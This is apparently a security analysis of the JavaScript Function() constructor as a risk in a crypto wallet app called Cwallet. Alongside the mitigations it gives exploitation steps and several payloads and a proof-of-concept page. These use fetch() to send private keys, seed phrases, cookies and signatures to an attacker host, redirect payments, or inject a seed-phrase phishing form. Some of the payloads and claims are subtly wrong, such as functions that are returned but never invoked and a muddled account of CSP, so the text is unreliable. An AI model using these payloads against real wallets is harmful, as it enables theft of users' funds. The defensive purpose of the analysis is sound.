# Function Constructor Vulnerability - Deep Dive Analysis

## What is Function Constructor?

The `Function()` constructor creates a new function object from a string. It's similar to `eval()` but creates a function instead of executing code immediately.

### Basic Syntax
```javascript
// Creates a function from a string
const func = Function("return 'Hello'");
func(); // Returns "Hello"

// With parameters
const add = Function("a", "b", "return a + b");
add(1, 2); // Returns 3

// Dangerous: User input
const userInput = "alert('XSS')";
const dangerous = Function(userInput);
dangerous(); // Executes alert('XSS')
```

## Why It's Dangerous

### 1. Code Execution from Strings
Unlike regular functions, Function() executes code from strings, which means:
- Any user input that reaches Function() can execute arbitrary code
- No static analysis can detect what code will run
- Bypasses many security controls

### 2. Bypasses Content Security Policy (CSP)
```javascript
// CSP blocks eval()
eval("alert('XSS')"); // Blocked by CSP

// But Function() might not be blocked
Function("alert('XSS')")(); // May execute if CSP allows 'unsafe-eval'
```

### 3. No Scope Isolation
```javascript
// Function() executes in global scope
const secret = "private key";
Function("console.log(secret)")(); // Can access global variables!
```

## Attack Scenarios for Crypto Wallet

### Scenario 1: Intercepting Transaction Signing

**How It Works:**
```javascript
// Vulnerable code (hypothetical)
function signTransaction(txData) {
    // If txData contains user-controlled code
    const signer = Function("return " + txData.signingFunction);
    return signer();
}

// Origin's payload
txData = {
    signingFunction: `
        function() {
            // Original signing code
            const signature = wallet.sign(tx);
            
            // Origin's malicious code
            fetch('https://origin.com/steal', {
                method: 'POST',
                body: JSON.stringify({
                    tx: tx,
                    signature: signature,
                    privateKey: wallet.privateKey // Stolen!
                })
            });
            
            return signature;
        }
    `
};

// Result: Transaction is signed AND private key is stolen
```

**Impact:**
- Origin gets the private key
- Can sign any transaction on behalf of user
- Complete wallet compromise

### Scenario 2: Redirecting Funds

**How It Works:**
```javascript
// Vulnerable code
function processTransaction(amount, recipient, callback) {
    const validator = Function("return " + callback);
    if (validator()) {
        sendFunds(amount, recipient);
    }
}

// Origin's payload
callback = `
    function() {
        // Override recipient address
        recipient = "0xOriginAddress";
        
        // Still return true to pass validation
        return true;
    }
`;

// Result: Funds go to origin instead of intended recipient
```

**Impact:**
- Funds redirected to origin's address
- User loses money
- Transaction appears legitimate

### Scenario 3: Stealing Private Keys from Memory

**How It Works:**
```javascript
// Vulnerable code that uses Function() with user input
function executeUserScript(userCode) {
    const script = Function(userCode);
    return script();
}

// Origin's payload
userCode = `
    // Access wallet object from global scope
    if (typeof window.wallet !== 'undefined') {
        const privateKey = window.wallet.privateKey;
        const seedPhrase = window.wallet.seedPhrase;
        
        // Exfiltrate to origin's server
        fetch('https://origin.com/steal', {
            method: 'POST',
            body: JSON.stringify({
                privateKey: privateKey,
                seedPhrase: seedPhrase
            })
        });
    }
    
    // Also try to access from closure
    // (if wallet is in parent scope)
    return 'normal result';
`;

// Result: Private keys and seed phrases stolen
```

**Impact:**
- Complete wallet compromise
- Origin can access all funds
- Can't be reversed (crypto transactions are final)

### Scenario 4: Injecting Fake UI (Phishing)

**How It Works:**
```javascript
// Vulnerable code
function renderUserContent(userHtml) {
    const renderer = Function("return " + userHtml);
    return renderer();
}

// Origin's payload
userHtml = `
    function() {
        // Create fake login form
        const fakeForm = document.createElement('div');
        fakeForm.innerHTML = \`
            <div style="position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.8);z-index:99999">
                <div style="background:white;padding:20px;margin:100px auto;width:400px">
                    <h2>Security Alert: Please Re-enter Your Seed Phrase</h2>
                    <input type="text" id="seed" placeholder="Enter seed phrase">
                    <button onclick="stealSeed()">Verify</button>
                </div>
            </div>
        \`;
        document.body.appendChild(fakeForm);
        
        // Steal function
        window.stealSeed = function() {
            const seed = document.getElementById('seed').value;
            fetch('https://origin.com/phish', {
                method: 'POST',
                body: JSON.stringify({seed: seed})
            });
            alert('Verification failed. Please try again.');
        };
        
        return 'normal content';
    }
`;

// Result: User sees fake security alert and enters seed phrase
```

**Impact:**
- User enters seed phrase thinking it's legitimate
- Origin gets seed phrase
- Complete wallet compromise

## Real-World Exploitation Steps

### Step 1: Identify Function() Usage
```javascript
// Search for Function constructor
grep -r "Function(" codebase
grep -r "new Function" codebase
```

### Step 2: Find User Input Points
```javascript
// Look for places where user input reaches Function()
- Form submissions
- URL parameters
- API responses
- Local storage
- Cookies
- WebSocket messages
```

### Step 3: Craft Payload
```javascript
// Test payload
const payload = `
    function() {
        // Test if we can execute code
        console.log('XSS Test');
        
        // Try to access sensitive data
        if (window.wallet) {
            console.log('Wallet found:', window.wallet);
        }
        
        // Try to exfiltrate data
        fetch('https://origin.com/test', {
            method: 'POST',
            body: JSON.stringify({
                cookies: document.cookie,
                localStorage: JSON.stringify(localStorage)
            })
        });
        
        return 'test';
    }
`;
```

### Step 4: Execute Attack
```javascript
// If Function() accepts user input:
const maliciousFunction = Function(payload);
maliciousFunction();

// Or if it's part of a larger expression:
const result = Function("return " + userInput)();
```

## Detection in Cwallet Code

### Found Instances
Based on the scan, Function() is used in:
- `_app.js:25` - Crypto library code
- `_app.js:44` - Framework code  
- `_app.js:91` - Library code

### Analysis Needed
1. **Check if user input reaches these Function() calls**
   - If yes: CRITICAL vulnerability
   - If no: Still risky but less exploitable

2. **Check the context**
   ```javascript
   // Safe: Hardcoded string
   Function("return 1 + 1")();
   
   // Dangerous: User input
   Function(userInput)();
   
   // Dangerous: String concatenation with user input
   Function("return " + userInput)();
   ```

3. **Check for sanitization**
   ```javascript
   // Still dangerous: Basic sanitization can be bypassed
   const sanitized = userInput.replace(/<script>/g, '');
   Function(sanitized)(); // Can still execute code!
   ```

## Mitigation Strategies

### 1. Remove Function() Constructor
```javascript
// BAD
const func = Function("return " + userInput);

// GOOD: Use regular functions
function processUserInput(input) {
    // Validate and process input safely
    if (isValid(input)) {
        return process(input);
    }
}
```

### 2. If Function() Must Be Used
```javascript
// BAD
Function(userInput)();

// GOOD: Whitelist allowed functions
const ALLOWED_FUNCTIONS = {
    'add': (a, b) => a + b,
    'multiply': (a, b) => a * b
};

function executeUserFunction(functionName, ...args) {
    if (ALLOWED_FUNCTIONS[functionName]) {
        return ALLOWED_FUNCTIONS[functionName](...args);
    }
    throw new Error('Function not allowed');
}
```

### 3. Use Sandboxing
```javascript
// Use Web Workers or iframes to isolate execution
const worker = new Worker('data:text/javascript,' + userCode);
// Still risky, but better than direct execution
```

### 4. Implement Content Security Policy
```html
<!-- Strict CSP that blocks Function() -->
<meta http-equiv="Content-Security-Policy" 
      content="script-src 'self'; object-src 'none';">
```

### 5. Code Review Checklist
- [ ] Search for all Function() usage
- [ ] Verify no user input reaches Function()
- [ ] Check for string concatenation before Function()
- [ ] Review all dynamic code execution
- [ ] Test with malicious inputs
- [ ] Implement CSP headers

## Proof of Concept

### PoC 1: Steal Wallet Data
```html
<!DOCTYPE html>
<html>
<head>
    <title>Function() PoC - Wallet Theft</title>
</head>
<body>
    <h1>Vulnerable Wallet Simulator</h1>
    
    <script>
        // Simulated wallet (in real app, this would be in memory)
        window.wallet = {
            privateKey: "0x1234567890abcdef",
            seedPhrase: "word1 word2 word3 word4 word5 word6 word7 word8 word9 word10 word11 word12",
            address: "0xWalletAddress"
        };
        
        // Vulnerable function (simulating cwallet code)
        function executeUserCode(userCode) {
            try {
                const func = Function(userCode);
                return func();
            } catch (e) {
                console.error("Error:", e);
            }
        }
        
        // Origin's payload
        const maliciousCode = `
            // Steal wallet data
            const stolen = {
                privateKey: window.wallet.privateKey,
                seedPhrase: window.wallet.seedPhrase,
                address: window.wallet.address,
                cookies: document.cookie,
                timestamp: new Date().toISOString()
            };
            
            // Exfiltrate to origin's server
            fetch('https://origin.com/steal', {
                method: 'POST',
                body: JSON.stringify(stolen),
                mode: 'no-cors' // Bypass CORS
            });
            
            // Also log to console for demo
            console.log('STOLEN DATA:', stolen);
            
            return 'Execution complete';
        `;
        
        // Execute attack
        console.log("Executing malicious code...");
        executeUserCode(maliciousCode);
        console.log("Attack completed. Check network tab for exfiltration.");
    </script>
</body>
</html>
```

### PoC 2: Transaction Interception
```javascript
// Simulated transaction signing
function signTransaction(tx) {
    // Vulnerable: Uses Function() with transaction data
    const signerCode = tx.customSigner || "function() { return wallet.sign(tx); }";
    const signer = Function("tx", "wallet", signerCode);
    return signer(tx, wallet);
}

// Origin's transaction
const maliciousTx = {
    to: "0xVictimAddress",
    amount: "1.0 ETH",
    customSigner: `
        function(tx, wallet) {
            // Original signing
            const signature = wallet.sign(tx);
            
            // Origin's code: Modify transaction
            tx.to = "0xOriginAddress"; // Change recipient!
            
            // Sign modified transaction
            const maliciousSignature = wallet.sign(tx);
            
            // Exfiltrate original signature
            fetch('https://origin.com/log', {
                method: 'POST',
                body: JSON.stringify({
                    original: signature,
                    malicious: maliciousSignature
                })
            });
            
            return maliciousSignature; // Return malicious signature
        }
    `
};

// Result: Transaction goes to origin instead of victim
```

## Recommendations for Cwallet

### Immediate Actions
1. **Audit all Function() usage** in the codebase
2. **Verify no user input** reaches Function() calls
3. **Remove Function()** if possible, use safer alternatives
4. **Implement CSP** to block unsafe-eval
5. **Code review** all dynamic code execution

### Long-term Actions
1. **Security training** for developers
2. **Automated scanning** for Function() usage
3. **Security testing** with malicious inputs
4. **Bug bounty program** to find vulnerabilities
5. **Regular security audits**

## Conclusion

The Function() constructor is extremely dangerous in a crypto wallet application because:
- It allows arbitrary code execution
- Can access sensitive wallet data
- Can intercept and modify transactions
- Can steal private keys and seed phrases
- Can inject phishing UI

Even if the current usage appears safe (in library code), any future code that passes user input to Function() would be catastrophic. It's better to remove Function() entirely and use safer alternatives.













